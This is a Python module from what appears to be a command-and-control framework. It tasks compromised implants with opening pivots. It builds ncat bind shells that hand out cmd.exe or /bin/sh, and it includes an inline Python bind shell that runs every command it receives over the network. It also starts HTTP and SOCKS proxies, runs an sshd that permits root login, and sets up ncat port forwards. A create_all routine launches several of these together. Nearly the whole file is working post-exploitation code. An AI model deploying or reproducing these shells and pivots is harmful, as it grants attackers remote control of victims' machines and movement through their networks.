"""
Bind Pivot — Bind pivot through implant
"""

import time
import socket
import threading
import logging
from typing import Dict, List, Optional, Any

import sys
import os
sys.path.append(os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__)))))

from core.server import manager, db, pivot_manager


class BindPivot:
    """
    Bind pivot module
    
    Methods:
    - Bind TCP shell
    - Bind HTTP proxy
    - Bind SOCKS proxy
    - Bind SSH tunnel
    - Bind port forward
    """
    
    @staticmethod
    def create_shell(implant_id: str, port: int = 4444, platform: str = "windows") -> Optional[int]:
        """
        Create bind shell on implant
        
        Args:
            implant_id: Beacon ID
            port: Port to bind
            platform: Platform (windows, linux, macos)
            
        Returns:
            Task ID or None
        """
        if platform == "windows":
            return manager.add_task(
                implant_id,
                f'ncat -lvnp {port} -e cmd.exe'
            )
        else:
            return manager.add_task(
                implant_id,
                f'ncat -lvnp {port} -e /bin/sh'
            )
    
    @staticmethod
    def create_python_shell(implant_id: str, port: int = 4444) -> Optional[int]:
        """
        Create bind shell using Python
        
        Args:
            implant_id: Beacon ID
            port: Port to bind
            
        Returns:
            Task ID or None
        """
        script = f"""
import socket
import subprocess
import os

PORT = {port}
sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
sock.bind(('0.0.0.0', PORT))
sock.listen(5)

while True:
    client, addr = sock.accept()
    client.send(b'Connected to shell\\r\\n')
    while True:
        data = client.recv(1024)
        if not data:
            break
        try:
            proc = subprocess.Popen(data.decode().strip(), shell=True,
                                    stdout=subprocess.PIPE, stderr=subprocess.PIPE)
            stdout, stderr = proc.communicate()
            client.send(stdout + stderr + b'\\r\\n')
        except Exception as e:
            client.send(str(e).encode() + b'\\r\\n')
    client.close()
"""
        return manager.add_task(
            implant_id,
            f'python3 -c "{script}"'
        )
    
    @staticmethod
    def create_http_proxy(implant_id: str, port: int = 8080) -> Optional[int]:
        """
        Create bind HTTP proxy
        
        Args:
            implant_id: Beacon ID
            port: Port to bind
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'python3 -m http.server {port}'
        )
    
    @staticmethod
    def create_socks_proxy(implant_id: str, port: int = 1080) -> Optional[int]:
        """
        Create bind SOCKS proxy
        
        Args:
            implant_id: Beacon ID
            port: Port to bind
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'socks5_proxy.exe --port {port} --bind'
        )
    
    @staticmethod
    def create_ssh(implant_id: str, port: int = 22, ssh_user: str = "root",
                   password: str = "") -> Optional[int]:
        """
        Create bind SSH server
        
        Args:
            implant_id: Beacon ID
            port: Port to bind
            ssh_user: SSH user
            password: SSH password
            
        Returns:
            Task ID or None
        """
        if password:
            return manager.add_task(
                implant_id,
                f'sshd -p {port} -o PermitRootLogin=yes -o PasswordAuthentication=yes -o "PermitEmptyPasswords=no"'
            )
        else:
            return manager.add_task(
                implant_id,
                f'sshd -p {port} -o PermitRootLogin=yes -o PasswordAuthentication=no'
            )
    
    @staticmethod
    def create_port_forward(implant_id: str, listen_port: int, forward_host: str, forward_port: int) -> Optional[int]:
        """
        Create bind port forward
        
        Args:
            implant_id: Beacon ID
            listen_port: Port to listen on
            forward_host: Host to forward to
            forward_port: Port to forward to
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'ncat -lvnp {listen_port} -c "ncat {forward_host} {forward_port}"'
        )
    
    @staticmethod
    def create_all(implant_id: str, port: int = 4444) -> Dict[str, Optional[int]]:
        """
        Create all bind pivots
        
        Args:
            implant_id: Beacon ID
            port: Base port
            
        Returns:
            Dictionary of task IDs
        """
        results = {}
        results["shell"] = BindPivot.create_shell(implant_id, port)
        results["python_shell"] = BindPivot.create_python_shell(implant_id, port + 1)
        results["http_proxy"] = BindPivot.create_http_proxy(implant_id, port + 2)
        results["socks_proxy"] = BindPivot.create_socks_proxy(implant_id, port + 3)
        return results
    
    @staticmethod
    def stop(implant_id: str, port: int) -> Optional[int]:
        """
        Stop bind pivot
        
        Args:
            implant_id: Beacon ID
            port: Port to stop
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'taskkill /F /IM ncat.exe 2>nul || pkill -f "ncat.*{port}"'
        )
    
    @staticmethod
    def check(implant_id: str, port: int) -> Optional[int]:
        """
        Check bind pivot
        
        Args:
            implant_id: Beacon ID
            port: Port to check
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'netstat -an | findstr ":{port}" || ss -tlnp | grep ":{port}"'
        )
